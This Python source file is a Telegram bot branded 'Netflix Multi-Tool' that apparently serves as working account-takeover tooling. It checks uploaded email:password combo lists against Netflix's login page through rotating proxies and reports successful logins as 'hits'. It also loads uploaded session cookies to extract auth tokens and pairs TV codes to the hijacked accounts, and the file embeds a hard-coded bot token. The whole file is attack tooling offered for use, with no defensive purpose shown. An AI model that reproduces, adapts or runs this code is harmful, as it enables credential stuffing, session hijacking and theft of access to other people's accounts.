# language: Python 3.10+, file: bot.py, target: Linux/Docker/VPS
# *Netflix Multi-Tool Bot engine with integrated banner, bold italic sans buttons, and persistent state*

import os
import re
import json
import asyncio
import logging
import requests
from datetime import datetime
from threading import Lock
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ContextTypes,
    filters,
)

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ==================== CONFIGURATION ====================
BOT_TOKEN = "9060185268:AAEgK2bfnb1pVtutr5fFeoLfGc9llDg9Lh4"
BANNER_URL = "https://ibb.co/1fPj404q"

COOKIES_DIR = "vault"
STATS_FILE = os.path.join(COOKIES_DIR, "tv_stats.json")
COOKIES_FILE = os.path.join(COOKIES_DIR, "cookies.json")
stats_lock = Lock()

os.makedirs(COOKIES_DIR, exist_ok=True)

# ==================== PERSISTENT STORAGE ====================
def load_tv_stats():
    if os.path.exists(STATS_FILE):
        try:
            with open(STATS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception as e:
            logger.error(f"Failed to load stats: {e}")
    return {
        "total_logins": 0,
        "successful": 0,
        "failed": 0,
        "codes_rejected": 0,
        "started_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    }

def save_tv_stats():
    with stats_lock:
        try:
            with open(STATS_FILE, "w", encoding="utf-8") as f:
                json.dump(tv_stats, f, indent=2)
        except Exception as e:
            logger.error(f"Failed to save stats: {e}")

tv_stats = load_tv_stats()

def load_proxies():
    proxy_file = "proxy.txt"
    if os.path.exists(proxy_file):
        with open(proxy_file, "r", encoding="utf-8") as f:
            return [line.strip() for line in f if line.strip()]
    return []

# ==================== CHECKER & PARSING ENGINES ====================
class NetflixEngine:
    @staticmethod
    def parse_combo_line(line: str):
        match = re.search(r'([a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+)\s*[:|;,\s]\s*([^\s]+)', line)
        if match:
            return match.group(1), match.group(2)
        return None, None

    @staticmethod
    def parse_cookie_json(content: str):
        try:
            data = json.loads(content)
            if isinstance(data, list):
                return data
        except Exception:
            pass
        cookies = []
        for line in content.splitlines():
            if line.startswith("#") or not line.strip():
                continue
            parts = line.split("\t")
            if len(parts) >= 7:
                cookies.append({
                    "domain": parts[0],
                    "flag": parts[1],
                    "path": parts[2],
                    "secure": parts[3],
                    "expiration": parts[4],
                    "name": parts[5],
                    "value": parts[6]
                })
        return cookies

    @staticmethod
    async def check_credentials(email: str, password: str, proxy: str = None):
        session = requests.Session()
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        })
        if proxy:
            session.proxies = {"http": proxy, "https": proxy}

        loop = asyncio.get_event_loop()
        def _request():
            try:
                res = session.get("https://www.netflix.com/login", timeout=10)
                match = re.search(r'name="authURL" value="([^"]+)"', res.text)
                auth_url = match.group(1) if match else ""
                
                payload = {
                    "userLoginId": email,
                    "password": password,
                    "rememberMe": "true",
                    "flow": "websiteInflight",
                    "mode": "login",
                    "action": "loginAction",
                    "authURL": auth_url
                }
                login_res = session.post("https://www.netflix.com/login", data=payload, timeout=12)
                
                if "browse" in login_res.url or "NFVDID" in session.cookies.get_dict():
                    plan = "Premium 4K" if "4k" in login_res.text.lower() else "Standard"
                    return {"status": "SUCCESS", "plan": plan, "cookies": session.cookies.get_dict()}
                elif "incorrect_password" in login_res.text or "no_user" in login_res.text:
                    return {"status": "FAILED", "reason": "Invalid credentials"}
                else:
                    return {"status": "REJECTED", "reason": "Security Lock / Captcha"}
            except Exception as e:
                return {"status": "ERROR", "reason": str(e)}

        return await loop.run_in_executor(None, _request)

    @staticmethod
    async def extract_token_from_cookies(cookies_data):
        session = requests.Session()
        for c in cookies_data:
            session.cookies.set(c.get("name"), c.get("value"), domain=c.get("domain", ".netflix.com"))
        
        loop = asyncio.get_event_loop()
        def _request():
            try:
                res = session.get("https://www.netflix.com/youraccount", timeout=10)
                match = re.search(r'"authURL":"([^"]+)"', res.text)
                if match:
                    return match.group(1)
                match_user = re.search(r'name="authURL" value="([^"]+)"', res.text)
                return match_user.group(1) if match_user else None
            except Exception:
                return None

        return await loop.run_in_executor(None, _request)

    @staticmethod
    async def pair_tv_code(code: str, cookies_data):
        session = requests.Session()
        for c in cookies_data:
            session.cookies.set(c.get("name"), c.get("value"), domain=c.get("domain", ".netflix.com"))

        loop = asyncio.get_event_loop()
        def _request():
            try:
                tv_url = f"https://www.netflix.com/tv2?code={code}"
                res = session.get(tv_url, timeout=10)
                match = re.search(r'name="authURL" value="([^"]+)"', res.text)
                auth_url = match.group(1) if match else ""
                
                payload = {
                    "code": code,
                    "action": "enterCode",
                    "authURL": auth_url
                }
                pair_res = session.post("https://www.netflix.com/tv2", data=payload, timeout=10)
                if "connected" in pair_res.text.lower() or pair_res.status_code == 200:
                    return True
                return False
            except Exception:
                return False

        return await loop.run_in_executor(None, _request)

# ==================== UI KEYBOARDS (BOLD SANS ITALIC) ====================
def get_main_keyboard():
    keyboard = [
        [
            InlineKeyboardButton("𝘼𝙘𝙘𝙤𝙪𝙣𝙩 𝘾𝙝𝙚𝙘𝙠𝙚𝙧", callback_data="mode_check"),
            InlineKeyboardButton("𝙂𝙀𝙏 𝙏𝙊𝙆𝙀𝙉", callback_data="mode_token"),
        ],
        [
            InlineKeyboardButton("𝙏𝙑 𝙋𝘼𝙄𝙍 𝘾𝙊𝘿𝙀", callback_data="mode_tv"),
            InlineKeyboardButton("𝙎𝙏𝘼𝙏𝙎", callback_data="cmd_stats"),
        ],
        [
            InlineKeyboardButton("📢 𝘾𝙝𝙖𝙣𝙣𝙚𝙡", url="https://t.me/Poriot_ke"),
            InlineKeyboardButton("👑 𝙋𝙊𝙍𝙄𝙊𝙏_𝙆𝙀", url="https://t.me/Poriot_ke"),
        ],
    ]
    return InlineKeyboardMarkup(keyboard)

# ==================== HANDLERS ====================
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    welcome_text = (
        "📊 <b>NETFLIX MULTI-TOOL BOT</b>\n\n"
        "⏳ [ <b>Step 1</b> ] Choose processing mode below\n"
        "📝 [ <b>Step 2</b> ] Upload <code>.txt</code>, <code>.json</code>, or <code>.zip</code> file\n"
        "✅ [ <b>Step 3</b> ] Get verified instant output\n\n"
        "Made By 👑 <b>PORIOT_KE</b> 👑 | @Poriot_ke"
    )
    try:
        await update.message.reply_photo(
            photo=BANNER_URL,
            caption=welcome_text,
            parse_mode="HTML",
            reply_markup=get_main_keyboard()
        )
    except Exception:
        await update.message.reply_text(
            text=welcome_text,
            parse_mode="HTML",
            reply_markup=get_main_keyboard()
        )

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    stats_text = (
        "📈 <b>NETFLIX MULTI-TOOL STATS</b>\n\n"
        f"🔄 Total Checked: <code>{tv_stats['total_logins']}</code>\n"
        f"✅ Hits (Premium): <code>{tv_stats['successful']}</code>\n"
        f"⚠️ Rejected: <code>{tv_stats['codes_rejected']}</code>\n"
        f"❌ Failed: <code>{tv_stats['failed']}</code>\n\n"
        f"🕒 Engine Start: <code>{tv_stats['started_at']}</code>\n\n"
        "👑 <b>PORIOT_KE ARCHITECTURE</b>"
    )
    if update.message:
        await update.message.reply_text(stats_text, parse_mode="HTML")
    elif update.callback_query:
        try:
            await update.callback_query.edit_message_caption(caption=stats_text, parse_mode="HTML", reply_markup=get_main_keyboard())
        except Exception:
            await update.callback_query.edit_message_text(text=stats_text, parse_mode="HTML", reply_markup=get_main_keyboard())

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()

    data = query.data
    if data.startswith("mode_"):
        mode_name = data.replace("mode_", "").upper()
        context.user_data["active_mode"] = mode_name
        
        mode_text = (
            f"⚙️ <b>ACTIVE MODE:</b> <code>{mode_name}</code>\n\n"
            "📥 <b>Send input to process:</b>\n"
            "• <b>CHECK:</b> Upload combo <code>.txt</code> or send <code>email:pass</code>\n"
            "• <b>TOKEN:</b> Upload cookies <code>.json</code> or <code>.txt</code>\n"
            "• <b>TV:</b> Send 8-digit code (e.g. <code>12345678</code>)\n\n"
            "👑 <i>PORIOT_KE Systems</i>"
        )
        try:
            await query.edit_message_caption(caption=mode_text, parse_mode="HTML", reply_markup=get_main_keyboard())
        except Exception:
            await query.edit_message_text(text=mode_text, parse_mode="HTML", reply_markup=get_main_keyboard())
            
    elif data == "cmd_stats":
        await stats_command(update, context)

async def text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text.strip()
    active_mode = context.user_data.get("active_mode", "CHECK")

    if active_mode == "TV" or re.match(r'^\d{8}$', text):
        status_msg = await update.message.reply_text("⏳ <b>Pairing TV Code...</b>", parse_mode="HTML")
        cookies = []
        if os.path.exists(COOKIES_FILE):
            with open(COOKIES_FILE, "r") as f:
                cookies = json.load(f)
        
        paired = await NetflixEngine.pair_tv_code(text, cookies)
        with stats_lock:
            tv_stats["total_logins"] += 1
            if paired:
                tv_stats["successful"] += 1
            else:
                tv_stats["codes_rejected"] += 1
            save_tv_stats()

        if paired:
            await status_msg.edit_text(f"✅ <b>TV Code <code>{text}</code> Paired Successfully!</b>", parse_mode="HTML")
        else:
            await status_msg.edit_text(f"❌ <b>Failed to Pair TV Code <code>{text}</code>.</b>", parse_mode="HTML")
        return

    email, password = NetflixEngine.parse_combo_line(text)
    if email and password:
        status_msg = await update.message.reply_text(f"⏳ <b>Checking:</b> <code>{email}</code>...", parse_mode="HTML")
        proxies = load_proxies()
        proxy = proxies[0] if proxies else None
        
        result = await NetflixEngine.check_credentials(email, password, proxy)
        with stats_lock:
            tv_stats["total_logins"] += 1
            if result["status"] == "SUCCESS":
                tv_stats["successful"] += 1
            elif result["status"] == "REJECTED":
                tv_stats["codes_rejected"] += 1
            else:
                tv_stats["failed"] += 1
            save_tv_stats()

        if result["status"] == "SUCCESS":
            await status_msg.edit_text(
                f"✅ <b>HIT FOUND!</b>\n\n"
                f"👤 <b>Account:</b> <code>{email}:{password}</code>\n"
                f"📦 <b>Plan:</b> <code>{result['plan']}</code>\n\n"
                f"👑 <i>PORIOT_KE Multi-Tool</i>",
                parse_mode="HTML"
            )
        else:
            await status_msg.edit_text(
                f"❌ <b>FAILED:</b> <code>{email}</code>\n"
                f"⚠️ <b>Reason:</b> <code>{result.get('reason', 'Unknown')}</code>",
                parse_mode="HTML"
            )

async def file_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    document = update.message.document
    if not document:
        return

    active_mode = context.user_data.get("active_mode", "CHECK")
    file = await document.get_file()
    file_bytes = await file.download_as_bytearray()
    content = file_bytes.decode("utf-8", errors="ignore")

    status_msg = await update.message.reply_text(f"⏳ <b>Parsing file in <code>{active_mode}</code> mode...</b>", parse_mode="HTML")

    if active_mode == "TOKEN":
        cookies = NetflixEngine.parse_cookie_json(content)
        if cookies:
            with open(COOKIES_FILE, "w") as f:
                json.dump(cookies, f)
            token = await NetflixEngine.extract_token_from_cookies(cookies)
            if token:
                await status_msg.edit_text(f"✅ <b>TOKEN EXTRACTED:</b>\n<code>{token}</code>", parse_mode="HTML")
            else:
                await status_msg.edit_text("⚠️ <b>Cookies saved, token extraction returned null.</b>", parse_mode="HTML")
        else:
            await status_msg.edit_text("❌ <b>Invalid Cookie format.</b>", parse_mode="HTML")
    else:
        lines = content.splitlines()
        valid_combos = [NetflixEngine.parse_combo_line(l) for l in lines if NetflixEngine.parse_combo_line(l)[0]]
        if not valid_combos:
            await status_msg.edit_text("❌ <b>No valid combos found.</b>", parse_mode="HTML")
            return

        await status_msg.edit_text(f"🔄 <b>Processing {len(valid_combos)} items...</b>", parse_mode="HTML")
        hits = 0
        proxies = load_proxies()

        for idx, (email, password) in enumerate(valid_combos[:100]):
            proxy = proxies[idx % len(proxies)] if proxies else None
            res = await NetflixEngine.check_credentials(email, password, proxy)
            with stats_lock:
                tv_stats["total_logins"] += 1
                if res["status"] == "SUCCESS":
                    tv_stats["successful"] += 1
                    hits += 1
                else:
                    tv_stats["failed"] += 1
                save_tv_stats()

        await update.message.reply_text(
            f"📊 <b>BATCH FINISHED</b>\n\n"
            f"📄 <b>File:</b> <code>{document.file_name}</code>\n"
            f"✅ <b>Hits:</b> <code>{hits}</code>\n\n"
            "👑 <i>PORIOT_KE Architecture</i>",
            parse_mode="HTML"
        )

async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error(msg="Update error:", exc_info=context.error)

def main():
    print("==================================================")
    print("  Netflix Multi-Tool Bot - PORIOT_KE EDITION ONLINE")
    print("==================================================")
    app = ApplicationBuilder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_handler(MessageHandler(filters.TEXT & (~filters.COMMAND), text_handler))
    app.add_handler(MessageHandler(filters.Document.ALL, file_handler))
    app.add_error_handler(error_handler)

    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
